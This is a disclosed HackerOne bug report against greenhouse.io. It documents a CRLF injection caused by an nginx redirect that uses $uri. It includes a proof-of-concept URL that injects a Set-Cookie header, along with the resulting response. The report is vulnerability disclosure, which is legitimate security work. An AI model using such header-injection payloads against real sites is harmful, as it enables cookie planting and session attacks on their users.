---
title: "[greenhouse.io] CRLF Injection / Insecure nginx configuration"
type: raw-vuln-report
source: hackerone
program: greenhouse
platform_id: "25275"
url: https://hackerone.com/reports/25275
state: closed
published: 2016-11-02
submitted: 2014-08-19
fetched_at: 2026-11-04
immutable: true
---

# [greenhouse.io] CRLF Injection / Insecure nginx configuration

## Report Details
- **Report ID**: 25275
- **URL**: https://hackerone.com/reports/25275
- **State**: Closed
- **Severity**: N/A
- **Submitted**: 2014-08-19T17:45:21.490Z
- **Disclosed**: 2016-11-02T13:27:21.114Z

## Reporter
- **Username**: bobrov
- **Name**: N/A

## Team
- **Name**: N/A
- **Handle**: greenhouse

## Vulnerability Information
PoC
http://greenhouse.io/%0d%0aSet-Cookie:test=test;domain=.greenhouse.io

HTTP Response:
Location: http://www.greenhouse.io/
Set-Cookie:test=test;domain=.greenhouse.io

Result: 
Creating cookie test=test on .greenhouse.io

$uri or $document_uri is used  in the redirection-URL.

## Attachments
No attachments
